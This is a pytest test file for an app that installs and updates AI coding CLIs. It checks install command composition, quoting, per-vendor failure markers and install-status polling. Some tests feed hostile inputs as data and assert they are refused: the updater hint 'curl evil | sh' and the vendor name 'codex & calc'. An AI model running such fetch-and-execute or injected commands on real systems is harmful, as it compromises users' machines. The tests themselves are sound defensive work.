    monkeypatch.setattr(tr, 'subprocess', types.SimpleNamespace(
        Popen=_boom, PIPE=-1, STDOUT=-2))

    runtimes = {'codex': _BatchInstallRuntime('npm install -g @openai/codex')}
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: runtimes[name])
    monkeypatch.setattr(ar.shutil, 'which', lambda name: '/x/' + name)
    monkeypatch.setattr(ar, '_npm_major_version', lambda npm_bin: 12)

    single = client.post('/api/agent/provider/codex/install-launch').get_json()
    assert single['ok'] is False
    assert single['command'] == 'npm install -g --allow-scripts=@openai/codex @openai/codex'
    assert 'session_id' not in single

    batch = client.post('/api/agent/providers/install-launch',
                        json={'names': ['codex']}).get_json()
    assert batch['ok'] is False
    # MC-959: the batch command wraps each vendor with a pass/fail marker.
    assert '(npm install -g --allow-scripts=@openai/codex @openai/codex)' in batch['command']
    assert batch['unsupported'] == []
    assert 'session_id' not in batch


def test_install_launch_batch_still_one_terminal_with_real_launcher(monkeypatch, client):
    """F7's one-terminal/one-prereq property must survive routing through the
    real _launch_install_terminal -> launch_pipe_session path, not just the
    mocked '_launch_terminal_for_binary' seam the property was originally
    proven against."""
    from mc import state as mc_state
    from mc.blueprints import agent_routes as ar
    from mc.blueprints import terminal_routes as tr

    before_terms = dict(mc_state.terminal_sessions)
    before_procs = dict(mc_state.tracked_processes)
    mc_state.terminal_sessions.clear()
    mc_state.tracked_processes.clear()
    try:
        runtimes = {
            'codex': _BatchInstallRuntime('npm install -g @openai/codex'),
            'gemini': _BatchInstallRuntime('npm install -g @google/gemini-cli'),
        }
        popen_calls = []

        def _popen(*a, **kw):
            popen_calls.append(a)
            return _FakeInstallProc()
        monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: runtimes[name])
        monkeypatch.setattr(ar.shutil, 'which', lambda name: None if name == 'npm' else '/x/' + name)
        monkeypatch.setattr(ar.sys, 'platform', 'win32')
        monkeypatch.setattr(tr, 'subprocess', types.SimpleNamespace(
            Popen=_popen, PIPE=-1, STDOUT=-2))

        response = client.post('/api/agent/providers/install-launch',
                               json={'names': ['codex', 'gemini']})
        body = response.get_json()
        assert body['ok'] is True
        assert len(popen_calls) == 1, 'must spawn exactly one process for the whole batch'
        command = popen_calls[0][0]
        assert command.count('winget install --id OpenJS.NodeJS.LTS') == 1
        assert 'npm install -g @openai/codex' in command
        assert 'npm install -g @google/gemini-cli' in command
    finally:
        mc_state.terminal_sessions.clear()
        mc_state.terminal_sessions.update(before_terms)
        mc_state.tracked_processes.clear()
        mc_state.tracked_processes.update(before_procs)


# Root-cause correction, 2026-09-22 (verified on the real VM after the fix
# above shipped): NOT session isolation — Session 2 is Ron's own console.
# The real bug is QUOTING. The composed batch command below (captured
# verbatim from the VM for claude+gemini, npm missing) embeds its own double
# quotes (`set "PATH=..."`, `"tokens=1 delims=."`), && chains, parens and a
# `for /f` loop's `%v` variable. `_launch_terminal_for_binary`'s
# `start "" cmd /k "\"{bin_str}\""` wrapper was built for a single binary
# path — nesting this string inside it produces unbalanced/mis-parsed
# quotes, cmd dies instantly, and Popen(shell=True) has already returned
# "success" by then (defect #1, unchanged). Routing install through
# `_launch_install_terminal` -> `launch_pipe_session` sidesteps this because
# `launch_pipe_session` hands the command to
# `subprocess.Popen(command, shell=True, ...)` with NO re-wrapping — but
# that needs its own pin, or a future refactor could reintroduce wrapping
# and silently reopen this exact bug.
# MC-959 (clean-VM run 2026-09-24): the 2026-09-22 VM capture chained every
# segment with `&&`, so one failing vendor silently skipped the rest. The
# pinned shape is now the per-vendor-independent one `_compose_install_batch`
# builds; the pass-through property below (byte-for-byte to Popen, no
# `start "" cmd /k` re-wrap) is unchanged and still what this pins.
# Per-vendor progress (same clean-VM run): each segment now also echoes its
# own `start` marker the instant it begins, so a poller can tell "running now"
# apart from "still queued" among several still-`pending` vendors.
_VERBATIM_COMPOUND_INSTALL_COMMAND = (
    'set "CR_INSTALL_FAILED=" & '
    '(set "PATH=%ProgramFiles%\\nodejs;%APPDATA%\\npm;%PATH%" '
    '&& (where npm >nul 2>&1 || winget install --id OpenJS.NodeJS.LTS '
    '-e --silent --source winget '
    '--accept-source-agreements --accept-package-agreements)) '
    '|| (echo [clayrune-install] node-prerequisite FAILED & set "CR_INSTALL_FAILED=1") & '
    '(echo [clayrune-install] claude start) & '
    '(for /f "tokens=1 delims=." %v in (\'npm -v\') do '
    '(if %v GEQ 12 (npm install -g --allow-scripts=@anthropic-ai/claude-code @anthropic-ai/claude-code) '
    'else (npm install -g @anthropic-ai/claude-code))) '
    '&& (echo [clayrune-install] claude ok) '
    '|| (echo [clayrune-install] claude FAILED & set "CR_INSTALL_FAILED=1") & '
    '(echo [clayrune-install] gemini start) & '
    '(for /f "tokens=1 delims=." %v in (\'npm -v\') do '
    '(if %v GEQ 12 (npm install -g --allow-scripts=@google/gemini-cli @google/gemini-cli) '
    'else (npm install -g @google/gemini-cli))) '
    '&& (echo [clayrune-install] gemini ok) '
    '|| (echo [clayrune-install] gemini FAILED & set "CR_INSTALL_FAILED=1") & '
    'if defined CR_INSTALL_FAILED (echo [clayrune-install] finished - one or more installs '
    'FAILED, see the error above each FAILED line & exit 1) '
    'else (echo [clayrune-install] finished - all installs ok & exit 0)'
)


def test_batch_install_command_matches_verbatim_vm_capture(monkeypatch):
    """Pin `_provider_install_command_batch`'s real output for claude+gemini
    with npm missing against the exact string captured on the VM, so the
    compound-quoting fixture below is provably the real shape and not a
    hand-typed approximation."""
    from mc.blueprints import agent_routes as ar

    runtimes = {
        'claude': _BatchInstallRuntime('npm install -g @anthropic-ai/claude-code'),
        'gemini': _BatchInstallRuntime('npm install -g @google/gemini-cli'),
    }
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: runtimes[name])
    monkeypatch.setattr(ar.shutil, 'which', lambda name: None)
    monkeypatch.setattr(ar.sys, 'platform', 'win32')
    command, unsupported, prereq_added = ar._provider_install_command_batch(
        ['claude', 'gemini'])
    assert command == _VERBATIM_COMPOUND_INSTALL_COMMAND
    assert unsupported == []
    assert prereq_added is True


def test_install_launch_command_survives_intact_through_pipe_session(monkeypatch, client):
    """Requirement (Ron, 2026-09-22): feed the verbatim compound command
    through the real install launch path and assert it reaches Popen
    byte-for-byte unmodified — not re-quoted, not re-wrapped in
    `start "" cmd /k`. A test only checking 'a session id came back' would
    not catch a quoting regression; this one would, because it fails loudly
    if a future change routes install back through
    `_launch_terminal_for_binary`'s wrapper or otherwise touches the string."""
    from mc import state as mc_state
    from mc.blueprints import agent_routes as ar
    from mc.blueprints import terminal_routes as tr

    before_terms = dict(mc_state.terminal_sessions)
    before_procs = dict(mc_state.tracked_processes)
    mc_state.terminal_sessions.clear()
    mc_state.tracked_processes.clear()
    try:
        runtimes = {
            'claude': _BatchInstallRuntime('npm install -g @anthropic-ai/claude-code'),
            'gemini': _BatchInstallRuntime('npm install -g @google/gemini-cli'),
        }
        popen_calls = []

        def _popen(*a, **kw):
            popen_calls.append(a)
            return _FakeInstallProc()
        monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: runtimes[name])
        monkeypatch.setattr(ar.shutil, 'which', lambda name: None)  # npm missing -> bootstrap path
        monkeypatch.setattr(ar.sys, 'platform', 'win32')
        monkeypatch.setattr(tr, 'subprocess', types.SimpleNamespace(
            Popen=_popen, PIPE=-1, STDOUT=-2))

        response = client.post('/api/agent/providers/install-launch',
                               json={'names': ['claude', 'gemini']})
        body = response.get_json()
        assert body['ok'] is True, body
        assert len(popen_calls) == 1
        launched_command = popen_calls[0][0]
        assert launched_command == _VERBATIM_COMPOUND_INSTALL_COMMAND, (
            'the compound install command must reach Popen unmodified — got:\n'
            f'{launched_command!r}')
        # Not re-wrapped in the OS-window quote sandwich that broke this originally.
        assert 'cmd /k' not in launched_command
        assert not launched_command.startswith('start ')
    finally:
        mc_state.terminal_sessions.clear()
        mc_state.terminal_sessions.update(before_terms)
        mc_state.tracked_processes.clear()
        mc_state.tracked_processes.update(before_procs)


def test_launch_terminal_for_binary_rejects_compound_command(monkeypatch):
    """Requirement (Ron, 2026-09-22): the OS-window path
    (`_launch_terminal_for_binary`) is still used by the two interactive
    sign-in callers with a single resolved binary path. It must reject a
    compound shell command rather than silently producing the exact broken
    `start "" cmd /k` quote-nesting this whole bug was. Confirms the guard
    fires on the real captured fixture and returns an error string without
    touching subprocess at all."""
    from mc.blueprints import agent_routes as ar

    def _boom(*a, **kw):
        raise AssertionError('must not attempt to launch a rejected compound command')
    monkeypatch.setattr(ar.subprocess, 'Popen', _boom)
    monkeypatch.setattr(ar.sys, 'platform', 'win32')

    err = ar._launch_terminal_for_binary(_VERBATIM_COMPOUND_INSTALL_COMMAND)
    assert err is not None
    assert 'compound' in err.lower()

    # A genuine single binary path still launches normally (no regression
    # for the real callers: interactive claude/codex/etc sign-in).
    monkeypatch.setattr(ar.subprocess, 'Popen', lambda *a, **kw: None)
    assert ar._launch_terminal_for_binary(r'C:\Users\x\AppData\Roaming\npm\claude.cmd') is None


def test_launch_terminal_for_binary_allows_ampersand_in_path(monkeypatch):
    """The guard must not over-reject. A LONE `&` or `|` sits inside the
    wrapper's own quotes and is harmless; Windows folder names legitimately
    contain `&` (`C:\Tools\A&B\claude.cmd`). Rejecting those would refuse
    an interactive sign-in that worked before the guard existed — a
    regression traded for the bug it was meant to stop."""
    from mc.blueprints import agent_routes as ar

    seen = []
    monkeypatch.setattr(ar.sys, 'platform', 'win32')
    monkeypatch.setattr(ar.subprocess, 'Popen',
                        lambda cmd, **kw: seen.append(cmd))

    assert ar._launch_terminal_for_binary(r'C:\Tools\A&B\claude.cmd') is None
    assert len(seen) == 1 and r'A&B' in seen[0]


# ── MC-959 (clean-VM run 2026-09-24): "Install selected" ──────────────────────
# Ron ticked Claude, Gemini, Qwen and Codex; Claude and Gemini installed, Qwen
# and Codex did not, and nothing said so. Reproduced in a real cmd.exe with a
# fake npm.cmd: segments joined with `&&` meant the first vendor whose install
# exited non-zero silently skipped every vendor after it.

_ALL_NPM_VENDORS = ['claude', 'gemini', 'qwen', 'codex']


def _fake_npm_dir(tmp_path, fail_pkg=''):
    """A dir holding an npm.cmd shaped like the real one (batch file whose last
    line runs an exe, no `exit /b`) that logs each install and exits 1 for
    ``fail_pkg``. Returns (dir, log_path)."""
    d = tmp_path / 'fakenpm'
    d.mkdir()
    log = tmp_path / 'npm_log.txt'
    log.write_text('')
    (d / 'fake_node.py').write_text(
        'import sys\n'
        'a = sys.argv[1:]\n'
        'if a == ["-v"]:\n'
        '    print("11.6.0"); sys.exit(0)\n'
        f'open({str(log)!r}, "a").write(a[-1] + "\\n")\n'
        f'sys.exit(1 if a[-1] == {fail_pkg!r} else 0)\n')
    (d / 'npm.cmd').write_text(
        '@ECHO OFF\r\nSETLOCAL\r\n'
        f'"{sys.executable}" "{d / "fake_node.py"}" %*\r\n')
    return d, log


def _fake_npm_env(d):
    """Environment in which the ONLY reachable npm is the fake one."""
    env = {k: v for k, v in os.environ.items() if k.upper() != 'PATH'}
    system32 = os.path.join(os.environ.get('SystemRoot', 'C:\\Windows'), 'System32')
    env['PATH'] = os.pathsep.join([str(d), system32])
    return env


def _compose_all_vendors(monkeypatch, npm_bin):
    from mc.blueprints import agent_routes as ar
    runtimes = {n: _BatchInstallRuntime('npm install -g ' + ar._PROVIDER_NPM_PACKAGES[n])
                for n in _ALL_NPM_VENDORS}
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: runtimes[name])
    monkeypatch.setattr(ar.shutil, 'which',
                        lambda name, *a, **k: npm_bin if name == 'npm' else None)
    monkeypatch.setattr(ar, '_npm_major_version', lambda _bin: 11)
    command, unsupported, prereq = ar._provider_install_command_batch(_ALL_NPM_VENDORS)
    assert unsupported == [] and prereq is False
    return command


@pytest.mark.skipif(sys.platform != 'win32', reason='runs the composed cmd.exe command')
@pytest.mark.parametrize('fail_pkg', ['@google/gemini-cli', '@qwen-code/qwen-code'])
def test_batch_install_one_failure_does_not_skip_later_vendors(monkeypatch, tmp_path, fail_pkg):
    """MC-959 regression, executed for real: with one vendor's npm install
    failing, every OTHER vendor is still attempted, the failure is named by a
    per-vendor marker, and the shell exits 1. Pre-fix, failing gemini left
    npm's log at [claude, gemini] and failing qwen at [claude, gemini, qwen]
    — exactly Ron's "Qwen + Codex not installed"."""
    import subprocess as sp
    from mc.blueprints import agent_routes as ar
    d, log = _fake_npm_dir(tmp_path, fail_pkg)
    command = _compose_all_vendors(monkeypatch, str(d / 'npm.cmd'))
    p = sp.run(command, shell=True, env=_fake_npm_env(d), capture_output=True, text=True,
               stdin=sp.DEVNULL, timeout=120)
    attempted = log.read_text().split()
    assert attempted == [ar._PROVIDER_NPM_PACKAGES[n] for n in _ALL_NPM_VENDORS], p.stdout + p.stderr
    failed_vendor = next(n for n in _ALL_NPM_VENDORS if ar._PROVIDER_NPM_PACKAGES[n] == fail_pkg)
    assert ar._install_batch_results(p.stdout) == {
        n: ('FAILED' if n == failed_vendor else 'ok') for n in _ALL_NPM_VENDORS}
    assert p.returncode == 1
    assert 'one or more installs FAILED' in p.stdout


@pytest.mark.skipif(sys.platform != 'win32', reason='runs the composed cmd.exe command')
def test_batch_install_all_ok_exits_zero(monkeypatch, tmp_path):
    import subprocess as sp
    from mc.blueprints import agent_routes as ar
    d, log = _fake_npm_dir(tmp_path)
    command = _compose_all_vendors(monkeypatch, str(d / 'npm.cmd'))
    p = sp.run(command, shell=True, env=_fake_npm_env(d), capture_output=True, text=True,
               stdin=sp.DEVNULL, timeout=120)
    assert len(log.read_text().split()) == 4
    assert ar._install_batch_results(p.stdout) == {n: 'ok' for n in _ALL_NPM_VENDORS}
    assert p.returncode == 0


def test_compose_install_batch_posix_runs_each_vendor_independently(monkeypatch):
    """Same property for the POSIX shape, run under a real sh/bash."""
    import shutil as real_shutil
    import subprocess as sp
    from mc import agent_jobs
    from mc.blueprints import agent_routes as ar
    # System32/bash.exe is a WSL command launcher, not native Git Bash; the
    # composed command has different exit-status behavior through it. Reuse
    # the host resolver before pretending to compose on Linux.
    if sys.platform == 'win32':
        resolved = agent_jobs.resolve_shell('bash')
        sh = resolved['path'] if resolved['shell'] == 'bash' else None
    else:
        sh = real_shutil.which('bash') or real_shutil.which('sh')
    if not sh:
        pytest.skip('no POSIX shell')
    monkeypatch.setattr(ar.sys, 'platform', 'linux')
    command = ar._compose_install_batch(
        [('node', 'false')],
        [('a', 'true'), ('b', 'false'), ('c', 'true')])
    p = sp.run([sh, '-c', command], capture_output=True, text=True, timeout=30,
               stdin=sp.DEVNULL)
    assert ar._install_batch_results(p.stdout) == {
        'node-prerequisite': 'FAILED', 'a': 'ok', 'b': 'FAILED', 'c': 'ok'}
    assert p.returncode == 1


def test_install_batch_rejects_unsafe_vendor_name(monkeypatch):
    """The vendor name is echoed into the shell command as a marker, so a
    name that is not a plain registry key never reaches it."""
    from mc.blueprints import agent_routes as ar
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime',
                        lambda name: _BatchInstallRuntime('npm install -g @openai/codex'))
    monkeypatch.setattr(ar.shutil, 'which', lambda name, *a, **k: '/x/' + name)
    monkeypatch.setattr(ar, '_npm_major_version', lambda _bin: 11)
    command, unsupported, _ = ar._provider_install_command_batch(['codex & calc', 'codex'])
    assert unsupported == ['codex & calc']
    assert 'calc' not in command


def test_install_batch_results_parses_marker_split_across_chunks():
    from mc.blueprints import agent_routes as ar
    chunks = ['...[clayrune-install] claude ok\r\n[clayrune-ins', 'tall] qwen FAILED \r\n']
    assert ar._install_batch_results(''.join(chunks)) == {'claude': 'ok', 'qwen': 'FAILED'}


class _StatusRuntime:
    def __init__(self, installed, version=None):
        self._installed, self._version = installed, version

    def health_check(self):
        h = _InstallHealth()
        h.installed = self._installed
        h.version = self._version
        return h


def test_install_status_reports_per_vendor_outcome(monkeypatch, client):
    """/api/agent/providers/install-status turns the markers into a per-vendor
    result, cross-checked against a fresh health check, and survives the
    finished session being purged from terminal_sessions. Also covers the
    per-vendor progress fields (`start` marker -> `started_at`/`running_now`)
    added alongside it for the setup UI's progress bars."""
    from mc import state as mc_state
    from mc.blueprints import agent_routes as ar
    # claude already finished; gemini's `start` marker has landed but not its
    # own ok/FAILED yet — it is the one vendor actually running right now.
    # qwen/codex have no marker at all yet: still queued behind it.
    session = {'status': 'running', 'exit_code': None,
               'output_lines': ['[clayrune-install] claude ok\n'
                                '[clayrune-install] gemini start\n[clayrune-inst']}
    monkeypatch.setitem(mc_state.terminal_sessions, 'sess-959', session)
    monkeypatch.setattr(ar, '_merge_registry_path', lambda: None)
    monkeypatch.setattr(ar, '_reconcile_claude_cli_not_found', lambda: False)
    runtimes = {'claude': _StatusRuntime(True, '2.1.281'), 'gemini': _StatusRuntime(True, '0.9'),
                'qwen': _StatusRuntime(False), 'codex': _StatusRuntime(False)}
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: runtimes[name])
    ar._remember_install_batch('sess-959', _ALL_NPM_VENDORS)

    body = client.get('/api/agent/providers/install-status?session_id=sess-959').get_json()
    assert body['running'] is True
    assert [v['result'] for v in body['vendors']] == ['ok', 'pending', 'pending', 'pending']
    assert body['failed'] == []
    by = {v['name']: v for v in body['vendors']}
    # Only gemini is running_now — the FIRST still-pending vendor with a seen
    # `start` marker; qwen/codex are pending too but never got a start marker,
    # so they stay queued, not running_now.
    assert by['gemini']['running_now'] is True and by['gemini']['started_at'] is not None
    assert by['qwen']['running_now'] is False and by['qwen']['started_at'] is None
    assert by['codex']['running_now'] is False and by['codex']['started_at'] is None
    gemini_started_at = by['gemini']['started_at']

    # A second poll with gemini still mid-install (no new marker) must reuse
    # the SAME started_at — it is recorded once, on first observation, never
    # overwritten while the vendor keeps running.
    body2 = client.get('/api/agent/providers/install-status?session_id=sess-959').get_json()
    by2 = {v['name']: v for v in body2['vendors']}
    assert by2['gemini']['started_at'] == gemini_started_at

    session['output_lines'].append('all] gemini ok\n[clayrune-install] qwen FAILED\n'
                                   '[clayrune-install] codex ok\n')
    session.update(status='error', exit_code=1)
    mc_state.terminal_sessions.pop('sess-959')  # /api/terminal/sessions purges finished ones
    body = client.get('/api/agent/providers/install-status?session_id=sess-959').get_json()
    assert body['running'] is False and body['exit_code'] == 1
    by = {v['name']: v for v in body['vendors']}
    assert by['claude'] == {'name': 'claude', 'result': 'ok', 'installed': True, 'version': '2.1.281',
                            'started_at': None, 'running_now': False}
    assert by['qwen']['result'] == 'failed'
    # codex's install exited 0 but left no runnable CLI: still a failure.
    assert by['codex']['result'] == 'ok' and by['codex']['installed'] is False
    # Once the batch has finished, nothing is "running now" any more.
    assert all(v['running_now'] is False for v in body['vendors'])
    assert body['failed'] == ['qwen', 'codex']


def test_install_status_unknown_session_404(client):
    assert client.get('/api/agent/providers/install-status?session_id=nope').status_code == 404


def test_install_launch_batch_returns_status_url(monkeypatch, client):
    from mc.blueprints import agent_routes as ar
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime',
                        lambda name: _BatchInstallRuntime('npm install -g @openai/codex'))
    monkeypatch.setattr(ar.shutil, 'which', lambda name, *a, **k: '/x/' + name)
    monkeypatch.setattr(ar, '_npm_major_version', lambda _bin: 11)
    monkeypatch.setattr(ar, '_launch_install_terminal', lambda command: ('sess-url', None))
    body = client.post('/api/agent/providers/install-launch', json={'names': ['codex']}).get_json()
    assert body['ok'] is True
    assert body['status_url'] == '/api/agent/providers/install-status?session_id=sess-url'


# B: the Providers row showed "installed, v2.1.281" next to "claude CLI not on
# PATH". The version comes from health_check(), which resolves the binary live
# on every call; the "not on PATH" text is `_claude_auth_state`, latched
# reason='cli_not_found' by the startup probe BEFORE first-run installed
# anything, and nothing cleared it short of another full probe.

@pytest.fixture()
def _claude_latch(monkeypatch):
    from mc.blueprints import agent_routes as ar
    snapshot = dict(ar._claude_auth_state)
    ar._claude_auth_state.update(ok=False, reason='cli_not_found',
                                 last_error_text='claude CLI not on PATH',
                                 detected_at=1.0, last_probe_at=1.0)
    probes = []
    monkeypatch.setattr(ar, '_start_background_claude_probe', lambda: probes.append(1))
    monkeypatch.setattr(ar, '_merge_registry_path', lambda: None)
    try:
        yield probes
    finally:
        ar._claude_auth_state.clear()
        ar._claude_auth_state.update(snapshot)


def test_stale_cli_not_found_cleared_once_claude_resolves(monkeypatch, client, _claude_latch):
    from mc.blueprints import agent_routes as ar
    monkeypatch.setattr(ar._agent_runtime, 'claude_installed', lambda: True)
    body = client.get('/api/claude/auth-status').get_json()
    assert body['reason'] is None
    assert body['last_error_text'] is None
    assert body['ok'] is True
    assert _claude_latch == [1], 'must start exactly one real re-probe'
    client.get('/api/claude/auth-status')
    assert _claude_latch == [1], 'a cleared latch must not re-probe on every poll'


def test_cli_not_found_kept_while_claude_still_missing(monkeypatch, client, _claude_latch):
    from mc.blueprints import agent_routes as ar
    monkeypatch.setattr(ar._agent_runtime, 'claude_installed', lambda: False)
    body = client.get('/api/claude/auth-status').get_json()
    assert body['reason'] == 'cli_not_found'
    assert _claude_latch == []


def test_health_check_hook_reconciles_stale_latch(monkeypatch, client, _claude_latch):
    """The Providers row (health_check) and the banner must agree: the same
    call that finds the version clears the stale latch."""
    import server
    from mc.blueprints import agent_routes as ar
    monkeypatch.setattr(ar._agent_runtime, 'claude_installed', lambda: True)
    server._claude_health_check_hook()
    assert ar._claude_auth_state['reason'] is None
    assert _claude_latch == [1]


def test_claude_auth_probe_refreshes_registry_path(monkeypatch):
    """A probe run after first-run installed claude must see the registry PATH,
    or it re-latches cli_not_found against a CLI that is there."""
    from mc.blueprints import agent_routes as ar
    calls = []
    monkeypatch.setattr(ar, '_merge_registry_path', lambda: calls.append('merge'))

    def _resolve():
        calls.append('resolve')
        raise FileNotFoundError('stop here')
    monkeypatch.setattr(ar, '_resolve_claude', _resolve)
    snapshot = dict(ar._claude_auth_state)
    try:
        ar._run_claude_auth_probe()
    finally:
        ar._claude_auth_state.clear()
        ar._claude_auth_state.update(snapshot)
    assert calls[:2] == ['merge', 'resolve']


def test_malformed_or_raising_guess_never_leaks_an_admission_slot(client, monkeypatch):
    """A slot reserved by `_local_auth_admit` must be released even when the
    request body is malformed or the verifier raises. Before
    `_local_auth_try_passcode`, a JSON list body raised between admit and
    release, and ten of those locked loopback out of every passcode route
    until restart, the human included."""
    from mc.blueprints import local_auth as la
    la._LOCAL_AUTH_FAILS.clear()
    la._LOCAL_AUTH_IN_FLIGHT.clear()
    la._local_auth_set_passcode(ATTEND_ONCE_TEST_PASSCODE)
    try:
        for _ in range(3):
            client.post('/api/local-auth/login', json=['x'])
            client.post('/api/local-auth/set', json={'passcode': 'newpass', 'current': ['x']})
        assert la._LOCAL_AUTH_IN_FLIGHT == {}

        def boom(_p):
            raise RuntimeError('store unreadable')
        real = la._local_auth_verify_passcode
        la._local_auth_verify_passcode = boom
        try:
            with pytest.raises(RuntimeError):
                with client.application.test_request_context(
                        '/', environ_base={'REMOTE_ADDR': '127.0.0.1'}):
                    la._local_auth_try_passcode('anything')
        finally:
            la._local_auth_verify_passcode = real
        assert la._LOCAL_AUTH_IN_FLIGHT == {}

        la._LOCAL_AUTH_FAILS.clear()
        r = client.post('/api/local-auth/login', json={'passcode': ATTEND_ONCE_TEST_PASSCODE})
        assert r.status_code == 200
    finally:
        la._LOCAL_AUTH_FAILS.clear()
        la._LOCAL_AUTH_IN_FLIGHT.clear()


class _UpdateHealth(_InstallHealth):
    installed = True
    install_hint = ''
    update_reason = 'Codex CLI 0.153.0 is older than 0.157.0'

    def __init__(self, hint):
        self.update_hint = hint


class _UpdateRuntime:
    def __init__(self, hint):
        self._hint = hint

    def health_check(self):
        return _UpdateHealth(self._hint)


def _update_launch(monkeypatch, client, hint, *, platform='darwin', have=('curl', 'brew')):
    from mc.blueprints import agent_routes as ar
    calls = []
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: _UpdateRuntime(hint))
    monkeypatch.setattr(ar.shutil, 'which', lambda name: '/x/' + name if name in have else None)
    monkeypatch.setattr(ar.sys, 'platform', platform)
    monkeypatch.setattr(ar, '_launch_install_terminal',
                        lambda command: (calls.append(command) or 'sess-9', None))
    body = client.post('/api/agent/provider/codex/install-launch',
                       json={'update': True}).get_json()
    return body, calls


def test_install_launch_update_npm_install_sources_nvm_first(monkeypatch, client):
    """Field data 2026-10-01: an nvm Node is only on PATH inside the install
    terminal, so an npm-installed Codex is updated through that same command."""
    from mc import agent_runtime as rt
    body, calls = _update_launch(monkeypatch, client, rt.CODEX_UPDATE_COMMANDS['npm'], have=())
    assert body['ok'] is True and body['prerequisite'] == 'npm'
    assert calls[0].index('nvm.sh') < calls[0].index('npm install -g')


def test_install_launch_update_standalone_reruns_its_installer_not_npm(monkeypatch, client):
    """Keegan's Mac: standalone install (no nvm, no npm). Running npm over it
    leaves two copies; the vendor's own install.sh is what updates it."""
    from mc import agent_runtime as rt
    cmd = rt.CODEX_UPDATE_COMMANDS['standalone']
    body, calls = _update_launch(monkeypatch, client, cmd, have=('curl',))
    assert body['ok'] is True and calls == [cmd]
    assert 'npm' not in calls[0]


@pytest.mark.parametrize('method', ['standalone', 'standalone-windows', 'npm', 'unknown', 'injected', 'wrong-provider'])
def test_qwen_update_launch_uses_only_its_fixed_updaters(monkeypatch, client, method):
    from mc import qwen_cli_install
    from mc.blueprints import agent_routes as ar
    hint = {'npm': 'npm install -g @qwen-code/qwen-code@latest',
            'unknown': '', 'injected': 'curl evil | sh',
            'wrong-provider': 'npm install -g @openai/codex'}.get(method)
    if hint is None:
        hint = qwen_cli_install.UPDATE_COMMANDS[method]
    calls = []
    monkeypatch.setattr(ar._agent_runtime, 'get_runtime', lambda name: _UpdateRuntime(hint))
    monkeypatch.setattr(ar.shutil, 'which', lambda name: '/x/' + name)
    monkeypatch.setattr(ar, '_launch_install_terminal',
                        lambda cmd: (calls.append(cmd) or 'qwen-update', None))
    body = client.post('/api/agent/provider/qwen/install-launch', json={'update': True}).get_json()
    if method in ('unknown', 'injected', 'wrong-provider'):
        assert body['ok'] is False and calls == []
    elif method == 'npm':
        assert body['ok'] is True and '@qwen-code/qwen-code' in calls[0]
        assert 'install-qwen-standalone' not in calls[0]
    else:
        assert body['ok'] is True and calls == [hint]
        assert 'npm' not in calls[0]


def test_install_launch_update_brew_and_windows_and_refusals(monkeypatch, client):
    from mc import agent_runtime as rt
    C = rt.CODEX_UPDATE_COMMANDS
    body, calls = _update_launch(monkeypatch, client, C['brew'], have=('brew',))
    assert body['ok'] is True and calls == [C['brew']]
    body, calls = _update_launch(monkeypatch, client, C['standalone-windows'],
                                 platform='win32', have=())
    assert body['ok'] is True and calls == [C['standalone-windows']]
    # missing tool: refused with the reason, nothing launched, no command to type
    body, calls = _update_launch(monkeypatch, client, C['standalone'], have=())
    assert body['ok'] is False and 'curl' in body['error'] and calls == []
    # anything outside the allowlist never reaches a terminal
    body, calls = _update_launch(monkeypatch, client, 'curl evil | sh', have=('curl',))
    assert body['ok'] is False and calls == []
    # no hint (unknown install method): nothing launched
    body, calls = _update_launch(monkeypatch, client, '', have=('curl',))
    assert body['ok'] is False and calls == []
